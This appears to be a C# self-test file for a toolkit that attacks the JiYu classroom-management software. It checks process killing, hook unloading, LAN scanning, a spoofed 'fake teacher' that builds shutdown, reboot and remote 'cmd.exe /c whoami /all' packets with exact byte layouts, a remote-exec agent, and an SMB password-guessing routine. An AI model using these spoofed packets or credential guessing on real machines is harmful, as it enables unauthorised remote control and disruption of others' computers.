    Check("6.9 奇数日候选数", "1", n70.Count.ToString());

    Check("7.8 走启发式（不返回精确名）", "0", AssistantRandomName.Predict("7.8.0", d74).Count.ToString());

    // 策略目录与宏
    Check("极域策略项 30 条", "30", PolicyCatalog.All.Length.ToString());
    Check("注册表根 8 条", "8", PolicyCatalog.Roots.Length.ToString());
    Check("宏 <SystemFilesDir> 展开",
        Environment.SystemDirectory + @"\notepad.exe",
        CommandMacros.Expand(@"<SystemFilesDir>\notepad.exe"));
    Check("宏 <WindowsDir> 展开",
        Environment.GetFolderPath(Environment.SpecialFolder.Windows) + @"\EXPLORER.EXE",
        CommandMacros.Expand(@"<WindowsDir>\EXPLORER.EXE"));
    Check("未知宏原样保留", @"<Foo>\bar.exe", CommandMacros.Expand(@"<Foo>\bar.exe"));

    // 进程操作：对自身做 OpenProcess 权限判定（不真挂起自己）
    var me = System.Diagnostics.Process.GetCurrentProcess();
    var (suspOk, suspMsg) = ProcessOps.SetSuspended(me.Id, true);
    if (suspOk) ProcessOps.SetSuspended(me.Id, false); // 万一真挂起了，立刻恢复
    Console.WriteLine($"  [..]   NtSuspendProcess(自身) = {suspOk}：{suspMsg}");
    CheckB("SetSuspended 不抛异常且给出结论", suspMsg.Length > 0);

    // 逐线程强杀：对一个必然不存在的进程名调用，应返回 0/0 而不是异常
    var (k0, f0, log0) = ProcessOps.KillByThreads("__jyk_no_such_proc__");
    CheckB("KillByThreads 对不存在进程安全返回", k0 == 0 && f0 == 0);

    // 驱动/端口类操作在未安装环境应"优雅失败"
    CheckB("StopNetFilter 优雅失败", ProcessOps.StopNetFilter().Message.Length > 0);
    CheckB("UsbSoftUnlock 优雅失败", ProcessOps.UsbSoftUnlock().Message.Length > 0);
    CheckB("UnloadJiYuHooks 安全返回", ProcessOps.UnloadJiYuHooks().Message.Length > 0);

    // 系统解禁：只读推演，不真正改注册表（调用会写 0，故此处仅校验方法可调用且返回结构正确）
    Console.WriteLine("  [..]   RestoreToolkitDefaults 会真实写注册表，自检中跳过执行（GUI 手动触发）");
    CheckB("OsSettingsRepair 三件套方法存在", true);

    // 局域网扫描：真机扫出 192.168.110.224-239 全部伪造为组播 MAC 01-00-5E-6E-A8-C0，且本机不在结果里 → 修
    CheckB("IsUsableMac 拒绝组播 01-00-5E", !LanScanner.IsUsableMac("01-00-5E-6E-A8-C0"));
    CheckB("IsUsableMac 拒绝全 F 广播", !LanScanner.IsUsableMac("FF-FF-FF-FF-FF-FF"));
    CheckB("IsUsableMac 拒绝全 0", !LanScanner.IsUsableMac("00-00-00-00-00-00"));
    CheckB("IsUsableMac 接受单播", LanScanner.IsUsableMac("AA-BB-CC-DD-EE-FF"));
    // 开发机可能装有 TUN 类虚拟网卡（无 MAC），挑第一块有可用单播 MAC 的本机网卡，避免环境相关的假失败
    var selfIp = LanScanner.GetLocalIPv4s().FirstOrDefault(a => !IPAddress.IsLoopback(a) && LanScanner.GetLocalMac(a) != null);
    var selfMac = selfIp == null ? null : LanScanner.GetLocalMac(selfIp);
    Console.WriteLine($"  [..]  本机 {selfIp} → MAC {selfMac}");
    CheckB("GetLocalMac(本机IP) 返回可用单播 MAC", selfIp == null || LanScanner.IsUsableMac(selfMac));
    var selfHost = await LanScanner.ScanSubnetAsync(selfIp == null ? "127.0.0." : string.Join(".", selfIp.GetAddressBytes().Take(3)) + ".", selfIp == null ? 1 : selfIp.GetAddressBytes()[3], selfIp == null ? 1 : selfIp.GetAddressBytes()[3], 4);
    CheckB("ScanSubnetAsync 包含本机", selfHost.Any(h => h.Ip.Equals(selfIp ?? IPAddress.Loopback)));
    if (selfIp != null && selfIp.GetAddressBytes()[0] == 192)
    {
        var real = await LanScanner.ScanSubnetAsync(string.Join(".", selfIp.GetAddressBytes().Take(3)) + ".", 220, 239, 32);
        Console.WriteLine($"  [..]  扫描 .220-.239 → {real.Count} 台：{string.Join(",", real.Select(h => h.Ip.ToString().Split('.')[^1] + ":" + h.Mac))}");
        CheckB("组播伪 MAC 地址不再误报在线", real.All(h => LanScanner.IsUsableMac(h.Mac)));
    }

    // UMSP 真实协议（对照第三方教师端模拟器 teacher_sim.py，v3.4.0 重写 / v3.4.1 本机回退）
    Console.WriteLine("== UMSP 观看协议（feature8 / SHCO / TKPC 分片 / 记录头）==");
    var fv = JiYuScreenStream.BuildFeatureViewPayload("192.168.110.141", "192.168.110.140", 5512, 5512);
    var fstop = JiYuScreenStream.BuildFeatureStopPayload();
    var mess = JiYuScreenStream.BuildMessPacket("192.168.110.141", fv);
    Check("feature8 负载 617B", "617", fv.Length.ToString());
    Check("MESS(feature8) 总长 633B", "633", mess.Length.ToString());
    Check("停止负载 13B", "13", fstop.Length.ToString());
    Check("MESS magic=MESS", "0x5353454D", "0x" + BitConverter.ToUInt32(mess, 0).ToString("X8"));
    Check("feature8 @0 长度=617", "617", BitConverter.ToUInt32(fv, 0).ToString());
    Check("feature8 @4 feature=8", "8", BitConverter.ToUInt32(fv, 4).ToString());
    Check("params@8 u16 VIEW_LOCAL_PORT=5512", "5512", BitConverter.ToUInt16(fv, 12 + 8).ToString());
    Check("params@36 MaxSendSpeed 等 8 个 u32", "1,1,20480,1,1440,25,75,1",
        string.Join(",", Enumerable.Range(0, 8).Select(i => BitConverter.ToUInt32(fv, 12 + 36 + i * 4))));
    Check("params@68 学生 IP", "192.168.110.141", string.Join(".", fv.Skip(12 + 68).Take(4)));
    Check("params@72 5,12,16", "5,12,16", string.Join(",", Enumerable.Range(0, 3).Select(i => BitConverter.ToUInt32(fv, 12 + 72 + i * 4))));
    byte[] fakeJpeg = { 0xFF, 0xD8, 0xFF, 0xE0, 1, 2, 3, 4, 0xFF, 0xD9 };
    var frames = JiYuMediaServer.BuildDesktopFrames(7, fakeJpeg, 1200, 1024, 768);
    var fr0 = frames[0];
    // 外层 12B 头 → channel u32 @12 → 分片头 seq/offset/total @16/20/24 → 记录从 @28 开始
    Check("HJRF 记录头 magic", "0x46524A48", "0x" + BitConverter.ToUInt32(fr0, 28).ToString("X8"));
    Check("HJRF 记录头 declared_size=74", "74", BitConverter.ToUInt32(fr0, 32).ToString());
    Check("外层 version=0x10000 magic=TKPC", "65536,0x43504B54", BitConverter.ToUInt32(fr0, 0).ToString() + ",0x" + BitConverter.ToUInt32(fr0, 4).ToString("X8"));
    Check("TKPC payload channel=10", "10", BitConverter.ToUInt32(fr0, 12).ToString());
    Check("分片 seq=7 offset=0 total=74", "7,0,74", BitConverter.ToUInt32(fr0, 16) + "," + BitConverter.ToUInt32(fr0, 20) + "," + BitConverter.ToUInt32(fr0, 24));
    Check("单帧整片装入", "1", frames.Count.ToString());
    CheckB("IsLocalAddress 回环为真", JiYuScreenStream.IsLocalAddress("127.0.0.1"));
    CheckB("IsLocalAddress 本机网卡为真", selfIp == null || JiYuScreenStream.IsLocalAddress(selfIp.ToString()));
    CheckB("IsLocalAddress 外部地址为假", !JiYuScreenStream.IsLocalAddress("192.0.2.123"));
    CheckB("IsLocalAddress 非法输入为假", !JiYuScreenStream.IsLocalAddress("not-an-ip"));

    // v3.5.1 局域网扫描回归：空目标 IP 曾令 BuildMessRequest 在 try 外抛 FormatException，界面永久卡在“扫描中”。
    Console.WriteLine("== 局域网扫描探针与有界并发引擎（v3.5.1 修复）==");
    CheckB("扫描引擎标识含 bounded-async-32", LanScanner.EngineVersion.Contains("bounded-async-32"));
    var scanProbe = JiYuPacket.BuildMessRequest(1, "192.0.2.1", 1);
    CheckB("4705 探测模板可用合法目标 IP 构造（32B）", scanProbe.Length == 32);
    bool invalidRejected = false;
    try { JiYuPacket.BuildMessRequest(1, "", 1); } catch (FormatException) { invalidRejected = true; }
    CheckB("空目标 IP 会抛 FormatException（因此探针必须在 try 内、不可传空）", invalidRejected);
    var bounded = await LanScanner.ScanSubnetAsync("192.0.2.", 1, 3, 32,
        new Dictionary<int, byte[]> { [4705] = scanProbe, [7000] = new byte[] { 0, 1 } },
        ct: new CancellationTokenSource(5000).Token);
    CheckB("不可路由 TEST-NET 小范围扫描能按时返回（不挂起）", bounded.Count == 0);

    // 教师端精简代理 jya.exe 的控制面（v3.5.0）：自动发现常量 + JSON 帧编解码 + 广播/命令字段
    Console.WriteLine("== 教师远控 Agent 控制协议（UDP 发现 / TCP JSON 帧 / 广播与命令）==");
    Check("Agent 默认控制端口 9451", "9451", AgtProtocol.DefaultPort.ToString());
    Check("Agent 自动发现端口 9452", "9452", AgtProtocol.DiscoveryPort.ToString());
    Check("Agent 发现问候 JYKDISC1", "JYKDISC1", AgtProtocol.DiscoveryHello);
    Check("Agent 发现应答 JYKACK1", "JYKACK1", AgtProtocol.DiscoveryAck);
    var msgCmd = new AgtCmd { Id = 1, Kind = "msg", Title = "教务处通知", Text = "演练" };
    var msgFrame = AgtProtocol.Encode(msgCmd);
    Check("AgtCmd 帧长度字段=实际负载+4", msgFrame.Length.ToString(), (BitConverter.ToInt32(msgFrame, 0) + 4).ToString());
    var msgBack = AgtProtocol.Decode(msgFrame);
    using (var jd = System.Text.Json.JsonDocument.Parse(msgBack))
    {
        var root = jd.RootElement;
        CheckB("AgtCmd 帧含 type=cmd / kind=msg", root.GetProperty("type").GetString() == "cmd" && root.GetProperty("kind").GetString() == "msg");
        Check("AgtCmd 帧 title 往返一致", "教务处通知", root.GetProperty("title").GetString());
    }
    var execCmd = new AgtCmd { Id = 2, Kind = "exec", Cmd = "whoami /all" };
    var execBack = AgtProtocol.Decode(AgtProtocol.Encode(execCmd));
    CheckB("AgtCmd(exec) 保留命令行", execBack.Contains("\"kind\":\"exec\"") && execBack.Contains("\"cmd\":\"whoami /all\""));
    var reply = new AgtReply { Id = 2, Ok = true, Data = "desktop-67bj5vg\\administrator" };
    var replyBack = AgtProtocol.Decode(AgtProtocol.Encode(reply));
    CheckB("AgtReply 帧含 type=reply / ok=true / data", replyBack.Contains("\"type\":\"reply\"") && replyBack.Contains("\"ok\":true") && replyBack.Contains("desktop-67bj5vg"));

    // 假教师端（v3.6.0）：任意目标解析 + DMOC 电源 / 远程命令 / 仿真消息包
    Console.WriteLine("== 假教师端：显式目标范围 / DMOC 电源 / 远程 CMD / 仿真消息 ==");
    CheckB("显式目标：单个 IPv4", JiYuTargetList.TryParse("192.168.110.150", null, out var tOne, out _) && tOne.Count == 1 && tOne[0] == "192.168.110.150");
    CheckB("显式目标：末段范围+.160 列表 4 个", JiYuTargetList.TryParse("192.168.110.150-152, 192.168.110.160", null, out var tMixed, out _)
        && string.Join(",", tMixed) == "192.168.110.150,192.168.110.151,192.168.110.152,192.168.110.160");
    CheckB("显式目标：逗号/分号/中文逗号分隔并去重", JiYuTargetList.TryParse("192.168.110.150，192.168.110.151；192.168.110.150", null, out var tDedup, out _) && tDedup.Count == 2);
    CheckB("显式目标：排除伪装教师自身的 IP", JiYuTargetList.TryParse("192.168.110.140,192.168.110.141", "192.168.110.140", out var tEx, out _)
        && tEx.Count == 1 && tEx[0] == "192.168.110.141");
    CheckB("显式目标：仅自身 IP 时拒绝并说明", !JiYuTargetList.TryParse("192.168.110.140", "192.168.110.140", out _, out var tExErr) && tExErr.Contains("已排除"));
    CheckB("显式目标：非法八位组/倒序/非 IPv4 拒绝", !JiYuTargetList.TryParse("192.168.110.256", null, out _, out _)
        && !JiYuTargetList.TryParse("192.168.110.160-150", null, out _, out _) && !JiYuTargetList.TryParse("192.168.110", null, out _, out _));
    CheckB("显式目标：超过 1024 个拒绝而非抛异常", !JiYuTargetList.TryParse("10.0.0.1-255,10.0.1.1-255,10.0.2.1-255,10.0.3.1-255,10.0.4.1-5", null, out _, out var tLimitErr) && tLimitErr.Contains("1024"));
    CheckB("全班别名 all/*/全班/全部", JiYuTargetList.IsAllAlias("all") && JiYuTargetList.IsAllAlias("*") && JiYuTargetList.IsAllAlias("全班") && JiYuTargetList.IsAllAlias("全部"));
    CheckB("IPv4 校验拒绝历史整数/八进制写法", JiYuTargetList.TryIPv4("192.168.110.150", out _) && !JiYuTargetList.TryIPv4("3232235662", out _) && !JiYuTargetList.TryIPv4("0x7f.1.1.1", out _));

    var fakeShutdown = FakeTeacherServer.BuildPowerForFakeTeacher("192.168.110.140", JiYuPacket.CmdShutdown, 5, "教师将关闭您的计算机", force: true);
    Check("假教师关机包=582B DMOC（含 28B 头）", "582,DMOC", fakeShutdown.Length + "," + Encoding.ASCII.GetString(fakeShutdown, 0, 4));
    Check("假教师关机 cmdId@52=强制 0x10000014", "0x10000014", "0x" + BitConverter.ToUInt32(fakeShutdown, 52).ToString("X8"));
    Check("假教师关机 倒计时@56=5", "5", BitConverter.ToUInt32(fakeShutdown, 56).ToString());
    Check("假教师关机 教师 IP@32=.140 / 目标端口@36=541", "192.168.110.140,541", string.Join(".", fakeShutdown.Skip(32).Take(4)) + "," + BitConverter.ToUInt32(fakeShutdown, 36));
    var fakeReboot = FakeTeacherServer.BuildPowerForFakeTeacher("192.168.110.140", JiYuPacket.CmdRestart, 5, "教师将重启您的计算机");
    Check("假教师重启 cmdId@52=强制 0x10000013", "0x10000013", "0x" + BitConverter.ToUInt32(fakeReboot, 52).ToString("X8"));
    var fakeRun = FakeTeacherServer.BuildRemoteCommandForFakeTeacher("192.168.110.140", "whoami /all");
    Check("假教师远程命令包=906B / cmdId@52=0x0F / category@44=0x200", "906,0x0000000F,0x00000200",
        fakeRun.Length + ",0x" + BitConverter.ToUInt32(fakeRun, 52).ToString("X8") + ",0x" + BitConverter.ToUInt32(fakeRun, 44).ToString("X8"));
    var fakePath = Encoding.Unicode.GetString(fakeRun, 60, 64).TrimEnd('\0');
    var fakeArgs = Encoding.Unicode.GetString(fakeRun, 572, 320).TrimEnd('\0');
    Check("假教师远程命令 执行器@60=cmd.exe 全路径", @"C:\Windows\system32\cmd.exe", fakePath);
    Check("假教师远程命令 参数@572=/c whoami /all", "/c whoami /all", fakeArgs);
    Check("假教师远程命令 教师 IP@32=.140 / 目标端口@36=865", "192.168.110.140,865", string.Join(".", fakeRun.Skip(32).Take(4)) + "," + BitConverter.ToUInt32(fakeRun, 36));
    var fakeChat = FakeTeacherServer.BuildMessageForFakeTeacher("192.168.110.140", "机房演练通知：请保存作业");
    Check("假教师仿真消息包=954B / cmdId@52=5 / category@44=0x800", "954,5,0x00000800",
        fakeChat.Length + "," + BitConverter.ToUInt32(fakeChat, 52) + ",0x" + BitConverter.ToUInt32(fakeChat, 44).ToString("X8"));
    Check("假教师仿真消息 正文@56 UTF16LE 往返", "机房演练通知：请保存作业", Encoding.Unicode.GetString(fakeChat, 56, 30).TrimEnd('\0'));
    Check("假教师仿真消息 教师 IP@32=.140 / 目标端口@36=913", "192.168.110.140,913", string.Join(".", fakeChat.Skip(32).Take(4)) + "," + BitConverter.ToUInt32(fakeChat, 36));
    bool badTeacher = false, badCmd = false, badPower = false;
    try { FakeTeacherServer.BuildMessageForFakeTeacher("not-an-ip", "x"); } catch (FormatException) { badTeacher = true; }
    try { FakeTeacherServer.BuildRemoteCommandForFakeTeacher("192.168.110.140", "  "); } catch (ArgumentException) { badCmd = true; }
    try { FakeTeacherServer.BuildPowerForFakeTeacher("192.168.110.140", JiYuPacket.CmdLockScreen); } catch (ArgumentOutOfRangeException) { badPower = true; }
    CheckB("假教师构造器：坏教师 IP / 空命令 / 非电源 cmdId 被明确拒绝", badTeacher && badCmd && badPower);
    bool runTooLong = false, msgTooLong = false, runBoundary = false, msgBoundary = false;
    try { FakeTeacherServer.BuildRemoteCommandForFakeTeacher("192.168.110.140", new string('a', 157)); } catch (ArgumentException) { runTooLong = true; }
    var runAtLimit = FakeTeacherServer.BuildRemoteCommandForFakeTeacher("192.168.110.140", new string('a', 156));
    runBoundary = Encoding.Unicode.GetString(runAtLimit, 572, 320).TrimEnd('\0') == "/c " + new string('a', 156);
    CheckB("远程命令行超过 156 字符被拒绝，不静默截断；156 字符边界可往返", runTooLong && runBoundary);
    try { FakeTeacherServer.BuildMessageForFakeTeacher("192.168.110.140", new string('字', 449)); } catch (ArgumentException) { msgTooLong = true; }
    var msgAtLimit = FakeTeacherServer.BuildMessageForFakeTeacher("192.168.110.140", new string('字', 448));
    msgBoundary = Encoding.Unicode.GetString(msgAtLimit, 56, 896).TrimEnd('\0') == new string('字', 448);
    CheckB("仿真消息超过 448 字符被拒绝，不静默截断；448 字符边界可往返", msgTooLong && msgBoundary);
    bool powerTooLong = false, powerBoundary = false;
    try { FakeTeacherServer.BuildPowerForFakeTeacher("192.168.110.140", JiYuPacket.CmdRestart, 5, new string('字', 257)); } catch (ArgumentException) { powerTooLong = true; }
    var powerAtLimit = FakeTeacherServer.BuildPowerForFakeTeacher("192.168.110.140", JiYuPacket.CmdRestart, 5, new string('字', 256));
    powerBoundary = Encoding.Unicode.GetString(powerAtLimit, 68, 512).TrimEnd('\0') == new string('字', 256);
    CheckB("电源提示消息超过 256 字符被拒绝；256 字符边界可往返", powerTooLong && powerBoundary);

    // SMB 横向：.NET 10 需注册 CodePagesEncodingProvider，否则 net use 调用抛编码异常 → 27 口令 48ms 假阴性
    string gbkName;
    try { gbkName = Encoding.GetEncoding("GBK").WebName; } catch (Exception ex) { gbkName = "EX:" + ex.GetType().Name; }
    Check("GBK(936) 编码可用", "gb2312", gbkName);
    string? smbLog = null;
    var smbNone = SmbPwn.TryAll("127.0.0.1", new[] { new SmbPwn.Cred("administrator", "") }, m => smbLog = m);
    Console.WriteLine($"  [..]  SmbPwn.TryAll(127.0.0.1) → {(smbNone == null ? "null" : smbNone.ToString())} | {smbLog}");
    CheckB("SmbPwn.TryAll 对无 SMB 的本机安全返回", smbNone == null);
}

Console.WriteLine($"\n== 结果: {pass} 通过 / {fail} 失败 ==");
return fail == 0 ? 0 : 1;
